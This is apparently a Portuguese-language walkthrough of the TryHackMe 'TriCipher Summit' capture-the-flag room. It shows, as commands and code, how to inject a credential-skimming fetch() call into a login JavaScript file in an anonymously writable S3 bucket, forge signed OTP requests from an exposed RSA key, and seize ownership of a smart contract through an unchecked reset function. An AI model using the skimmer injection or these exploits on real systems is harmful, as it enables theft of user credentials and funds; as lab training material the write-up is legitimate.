# TriCipher Summit

Sala: [TryHack3M: TriCipher Summit](https://tryhackme.com/room/tryhack3mencryptionchallenge)

Esta sala reúne três desafios no mesmo laboratório. Inicie a **Lab Machine**, espere os serviços terminarem de subir e use a AttackBox ou uma máquina conectada à VPN. Todas as URLs abaixo usam o IP da sua instância:

```bash
export IP=<IP_DA_SALA>
nmap -Pn -sT -sV -p22,443,5000,8000,3000,8545 "$IP"
```

As portas 443 e 8000 servem um repositório de objetos compatível com S3; a 5000 mostra a página de login. A aplicação carrega seu código de login de `https://cdn.tryhackm3.loc/libraries/form-submit.js`. O nome de host pode ser associado ao IP com `/etc/hosts` ou `curl --resolve`.

## Prova 1: cadeia de suprimentos do login

Enumere o bucket e leia os dois arquivos JavaScript. Em `form-submit.js`, localize a criação da variável `rawdata`: ela contém o usuário e a senha **antes** de serem cifrados para envio ao servidor. O bucket permite a substituição anônima desse arquivo, então é possível acrescentar uma requisição que grave o valor em um arquivo recuperável no próprio bucket.

```bash
curl -s "http://$IP:8000/libraries/"
curl -s "http://$IP:8000/libraries/form-submit.js" -o form-submit.original.js
```

Guarde a cópia original para restaurá-la ao terminar. Na cópia de trabalho, acrescente logo após a linha que cria `rawdata` uma chamada `fetch` para o endpoint de upload da interface S3 Ninja:

```javascript
fetch('https://cdn.tryhackm3.loc/ui/libraries?upload&filename=creds.txt', {
  method: 'POST',
  headers: {'Content-Type': 'text/plain'},
  body: rawdata
}).catch(() => {});
```

Grave a cópia alterada e confirme que a mesma URL servida ao navegador recebeu a modificação. Aguardar o login simulado do laboratório pode levar alguns minutos:

```bash
curl -s -X PUT --data-binary @form-submit.modified.js \
  "http://$IP:8000/libraries/form-submit.js"
curl -s "http://$IP:8000/libraries/form-submit.js" | grep 'creds.txt'
curl -s "http://$IP:8000/libraries/creds.txt"
```

Com as credenciais capturadas, examine a lógica de `form-submit.js`: ela gera uma chave AES de 16 bytes, transforma seu Base64 com ROT13 para compor `mac`, cifra `username=...&password=...` com AES-CBC e IV fixo, e assina o mesmo texto com a chave RSA privada **incluída no próprio JavaScript**. Reproduza esse POST em `/login` ou faça o login no navegador. Decodifique o valor Base64 de `result=` retornado pela API. A resposta traz a primeira flag e aponta a etapa seguinte.

## Prova 2: analisar o OTP

Abra `https://<IP_DA_SALA>:5000/supersecretotp` e leia `static/form-submit2.js`. A rotina usa o mesmo esquema criptográfico, agora sobre o texto `otp=<VALOR>`. O segredo RSA já está exposto e a chave AES vai dentro de `mac`; por isso você pode montar uma requisição válida sem depender do formulário.

1. Extraia e decodifique a string Base64 de `privkey` para importar a chave RSA PKCS#8.
2. Gere 16 bytes aleatórios para a chave AES. Calcule `mac = ROT13(Base64(chave))`.
3. Cifre `otp=0000` com AES-CBC, preenchimento PKCS#7 e IV ASCII `0000000000000000`. Faça a assinatura RSA PKCS#1 v1.5 com SHA-256 sobre o texto original.
4. Envie `mac`, `data` e `sign` por POST para `/supersecretotp`.
5. Decodifique o valor `result=` da resposta com a mesma chave AES. A mensagem de erro revela o OTP esperado. Repita com o valor informado e leia a segunda flag na resposta.

O script [tricipher_otp.py](scripts/tricipher_otp.py) automatiza essas etapas a partir do JavaScript da **sua** instância:

```bash
python3 scripts/tricipher_otp.py "$IP" 0000
python3 scripts/tricipher_otp.py "$IP" <OTP_REVELADO>
```

## Prova 3: tomar o controle do contrato

Após o OTP correto, a porta 3000 abre o desafio de blockchain. Consulte `/challenge` para obter endereço do contrato, carteira e chave privada **temporária do laboratório**, além do endereço RPC. Não publique a chave. Consulte `/challenge/source` e decodifique o texto Base64 para ler o contrato Solidity:

```bash
curl -s "http://$IP:3000/challenge"
curl -s "http://$IP:3000/challenge/source" \
  | python3 -c 'import sys,json,base64; print(base64.b64decode(json.load(sys.stdin)[0]).decode())'
```

O objetivo é tornar `isSolved()` verdadeiro. A função `transferDeposit()` exige que o chamador seja `owner`, mas a função `reset(address)` muda o proprietário **sem verificar quem a chamou**. Assine uma transação `reset(<SUA_CARTEIRA>)` usando a chave fornecida em `/challenge`, confirme que `owner()` passou a ser essa carteira e só então envie `transferDeposit()`. Leia os recibos das duas transações: `status=1` indica que ambas foram executadas. Confirme `isSolved() == true` e consulte `/challenge/solve` para obter a terceira flag.

O script [tricipher_contract.py](scripts/tricipher_contract.py) executa e confere essa sequência na rede isolada da sala:

```bash
python3 scripts/tricipher_contract.py "$IP"
```

## Limpeza

Restaure o JavaScript original e remova o arquivo temporário de credenciais. Em seguida, encerre a Lab Machine:

```bash
curl -s -X PUT --data-binary @form-submit.original.js \
  "http://$IP:8000/libraries/form-submit.js"
curl -s -X DELETE "http://$IP:8000/libraries/creds.txt"
```

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is Flag 1? | `THM{the...}` |
| 1 | 2 | What is Flag 2? | `THM{Cus...}` |
| 1 | 3 | What is Flag 3? | `THM{emp...}` |

## Arquivos auxiliares

- [tricipher_contract.py](scripts/tricipher_contract.py) - Interage com o contrato da etapa TriCipher.
- [tricipher_otp.py](scripts/tricipher_otp.py) - Calcula e testa os códigos temporários.
